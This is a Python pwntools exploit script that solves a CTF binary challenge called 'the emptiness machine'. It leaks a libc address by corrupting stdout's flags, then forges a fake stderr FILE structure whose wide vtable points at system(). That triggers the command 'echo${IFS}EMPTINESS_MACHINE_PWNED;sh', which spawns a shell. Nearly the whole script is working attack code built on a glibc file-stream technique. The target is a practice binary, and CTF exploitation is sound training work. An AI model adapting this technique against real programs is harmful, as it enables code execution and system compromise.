from pwn import *

elf = ELF('/home/kaizo/challenges/pwn/cyber-apocalypse-ctf/emptiness_machine/the_emptiness_machine', checksec=False)
libc = ELF('/home/kaizo/challenges/pwn/cyber-apocalypse-ctf/emptiness_machine/glibc/libc.so.6', checksec=False)

loader = '/home/kaizo/challenges/pwn/cyber-apocalypse-ctf/emptiness_machine/glibc/ld-linux-x86-64.so.2'
libc_dir = '/home/kaizo/challenges/pwn/cyber-apocalypse-ctf/emptiness_machine/glibc'

p = process([loader, '--library-path', libc_dir, elf.path], level='error')

# 1. First write: stdout leak
p.recvuntil(b": ")
payload1 = p32(0xfbad1800) + p32(0) + p64(0)*3 + b"\x00"
p.sendline(payload1)

data = p.recvrepeat(1.5)

# Extract libc base via _IO_wfile_jumps
_IO_wfile_jumps_leak = None
for i in range(175, len(data) - 7):
    val = u64(data[i:i+8])
    if (val & 0xfff) == (libc.symbols['_IO_wfile_jumps'] & 0xfff):
        _IO_wfile_jumps_leak = val
        break

if _IO_wfile_jumps_leak is None:
    print("[-] Leak failed!")
    p.close()
    exit(1)

libc_base = _IO_wfile_jumps_leak - libc.symbols['_IO_wfile_jumps']
system_addr = libc_base + libc.symbols['system']
stderr_addr = libc_base + libc.symbols['_IO_2_1_stderr_']
_IO_wfile_jumps_addr = libc_base + libc.symbols['_IO_wfile_jumps']

print(f"[+] Leaked libc_base: {hex(libc_base)}")
print(f"[+] system: {hex(system_addr)}")
print(f"[+] stderr: {hex(stderr_addr)}")
print(f"[+] _IO_wfile_jumps: {hex(_IO_wfile_jumps_addr)}")

# 2. Second write: stderr FSOP (224 bytes)
cmd = b"echo${IFS}EMPTINESS_MACHINE_PWNED;sh\x00"

fake_stderr = bytearray(224)

# Command at 0x00
fake_stderr[0:len(cmd)] = cmd

# fp->_IO_write_base (0x20) = 0, fp->_IO_write_ptr (0x28) = 1
fake_stderr[0x20:0x28] = p64(0)
fake_stderr[0x28:0x30] = p64(1)

# Target function system_addr at offset 0x80
fake_stderr[0x80:0x88] = p64(system_addr)

# wide_data pointer at 0xa0
wide_data_addr = stderr_addr - 0x10
fake_stderr[0xa0:0xa8] = p64(wide_data_addr)

# At stderr_addr + 0x08 (wide_data + 0x18): 0
fake_stderr[0x08:0x10] = p64(0)

# wide_vtable pointer at offset 0xd0 of stderr (wide_data + 0xe0):
wide_vtable_addr = stderr_addr + 0x80 - 0x68
fake_stderr[0xd0:0xd8] = p64(wide_vtable_addr)

# mode at 0xc0 = 1
fake_stderr[0xc0:0xc4] = p32(1)

# vtable pointer at 0xd8 = _IO_wfile_jumps_addr
fake_stderr[0xd8:0xe0] = p64(_IO_wfile_jumps_addr)

# Check whitespace
has_ws = [(i, hex(b)) for i, b in enumerate(fake_stderr) if b in [0x09, 0x0a, 0x0b, 0x0c, 0x0d, 0x20]]
print("Whitespace bytes in fake_stderr:", has_ws)

p.sendline(fake_stderr)

try:
    p.sendline(b"echo REALLY_PWNED")
    res = p.recvrepeat(2)
    print("Local output received:")
    print(repr(res))
    if b"EMPTINESS_MACHINE_PWNED" in res:
        print("\n[*** LOCAL EXPLOIT VERIFIED SUCCESS! ***]")
except Exception as e:
    print("Exception:", e)

p.close()
